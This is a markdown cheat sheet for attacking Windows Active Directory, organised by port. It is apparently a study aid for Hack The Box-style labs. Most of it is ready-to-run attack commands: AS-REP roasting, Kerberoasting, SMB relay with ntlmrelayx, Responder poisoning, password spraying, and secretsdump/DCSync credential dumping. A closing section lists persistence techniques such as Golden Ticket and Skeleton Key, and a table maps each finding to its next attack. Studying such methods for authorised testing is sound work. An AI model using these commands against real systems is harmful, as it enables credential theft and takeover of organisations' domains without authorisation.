## **🔍 Recon & Enumeration (By Port)**

### **📌 53/tcp – DNS (Domain Name System)**

✅ Check for **Zone Transfer** (AXFR):

```
dig axfr @<IP> <domain>
```

✅ Enumerate **subdomains & hosts**:

```
nslookup -type=SRV _ldap._tcp.dc._msdcs.<domain> <IP>
```

---

### **📌 88/tcp – Kerberos**

**

✅ **AS-REP Roasting (Users without Pre-Authentication)**:

```
GetNPUsers.py <domain>/ -dc-ip <IP> -no-pass -usersfile users.txt
```

✅ **Kerberoasting (Service Accounts)**:

```
GetUserSPNs.py <domain>/<user>:<password> -dc-ip <IP> -request
```

---

### **📌 135/tcp, 593/tcp, 496xx/tcp – MSRPC (Remote Procedure Call)**

✅ Enumerate **RPC services**:

```
rpcclient -U "" -N <IP>
```

After Success
✅ Query **domain users & groups**:

```
enumdomusers
```

✅ List **password policy**:

```
getdompwinfo
```

---

### **📌 139/tcp, 445/tcp – SMB (Server Message Block)**

✅ **Check for anonymous access**:

```
smbclient -L //<IP> -N
```

✅ **Enumerate shares**:

```
crackmapexec smb <IP> --shares
```

✅ **Check writable shares**:

```
smbmap -H <IP>
```

✅ **Extract GPP Passwords (SYSVOL)**:

```
find /mnt/smb/* -type f -iname "*.xml"
```

✅ **Check for LLMNR/NBT-NS Poisoning** (Responder attack):

```
responder -I eth0
```

---

### **📌 389/tcp, 3268/tcp – LDAP (Lightweight Directory Access Protocol)**

✅ **Check for Anonymous Bind**:

```
ldapsearch -x -H ldap://<IP> -b "DC=<domain>,DC=com"
```

✅ **Enumerate Users**:

```
ldapsearch -x -H ldap://<IP> -D "<USER>@<domain>" -w "<PASSWORD>" -b "DC=<domain>,DC=com" "(objectClass=user)"
```

✅ **Getting Users in txt file:
```
ldapsearch -x -H ldap://10.129.135.199 -b "DC=htb,DC=local" '(objectClass=User)' "sAMAccountName" | grep "sAMAccountName: " | awk '{print $2}' | grep -vE '^\$|SM_|HealthMailbox|DefaultAccount|Guest|FOREST|EXCH' > users.txt
```

✅ **Dump Group Memberships**:

```
ldapsearch -x -H ldap://<IP> -b "DC=<domain>,DC=com" "(objectClass=group)"
```

---

### **📌 445/tcp – SMB (Again, for NTLM Authentication Attacks)**

✅ **SMB Relay Attack** (if signing is not required):

```
ntlmrelayx.py -tf targets.txt -smb2support
```

✅ **Extract SAM hashes via SMB (if admin)**:

```
secretsdump.py <domain>/<user>:<password>@<IP>
```

---

### **📌 464/tcp – kpasswd (Kerberos Change/Set Password)**

✅ **Check for weak password policies**:

```
rpcclient -U "<user>%<password>" <IP> -c "getdompwinfo"
```

---

### **📌 5985/tcp – WinRM (Windows Remote Management)**

✅ **Check for Valid Login**:

```
evil-winrm -i <IP> -u "<USER>" -p "<PASSWORD>"
```

✅ **If login succeeds**:

- **Run PowerShell enumeration (WinPEAS)**
- **Check for stored credentials**
- **Check for privilege escalation paths**

---

### **📌 9389/tcp – .NET Message Framing (DCSync)**

✅ If **Domain Admin**, dump AD credentials:

```
secretsdump.py <domain>/<admin>:<password>@<IP>
```

---

### **📌 47001/tcp – Windows API (Potential RCE)**

✅ **Check for RCE via Windows API**

```
curl http://<IP>:47001/wsman
```

---

### **📌 General Attacks**

✅ **Password Spraying (Common for Multiple Ports)**:

```
crackmapexec smb <IP> -u users.txt -p passwords.txt --no-bruteforce
```

✅ **NTLM Hash Capture (Responder)**:

```
responder -I eth0
```

✅ **Check for MS14-068 (Kerberos Exploit)**

- If running Windows 2008/2012, test for **Kerberos Ticket Manipulation Attack**.

---

## **🚀 Post-Exploitation Goals**

✅ **Privilege Escalation (WinPEAS, PowerUp, SharpHound)** ✅ **Dump NTDS.dit for Domain Credentials** ✅ **Pass-the-Hash & Pass-the-Ticket (Mimikatz, Rubeus)** ✅ **Persistence (Golden Ticket, Silver Ticket, Skeleton Key)** ✅ **Lateral Movement (BloodHound, CrackMapExec, Impacket)**

---

### **🎯 Prioritization Based on Findings**

|**Finding**|**Next Step**|
|---|---|
|**Anonymous SMB Access**|Check for **password leaks, GPP passwords**|
|**LDAP Enumeration Works**|Extract users, groups, and **look for weak policies**|
|**Kerberos Pre-Auth Disabled**|**AS-REP Roasting** attack|
|**Users with SPNs**|**Kerberoasting attack**|
|**SMB Signing Disabled**|**SMB Relay attack**|
|**WinRM Open + Creds**|**Get a shell via Evil-WinRM**|
|**Admin Privileges Gained**|**DCSync, Dump NTDS.dit, Full Domain Compromise**|

---

## **🛠️ Tools to Use**

- **Nmap** → Initial scanning (`-p- -sCV`)
- **BloodHound/SharpHound** → AD mapping
- **Impacket** (`secretsdump.py`, `GetUserSPNs.py`)
- **Evil-WinRM** → Remote command execution
- **Responder** → NTLM relay & credential capture
- **Mimikatz/Rubeus** → Kerberos attacks

---

### **🔚 Final Notes**

✅ Always **enumerate first** before attacking.  
✅ Focus on **password-based attacks** before trying privilege escalation.  
✅ If **low privileges**, pivot using **BloodHound & WinPEAS**.  
✅ If **Domain Admin**, extract **NTDS.dit** & **DCSync attack**.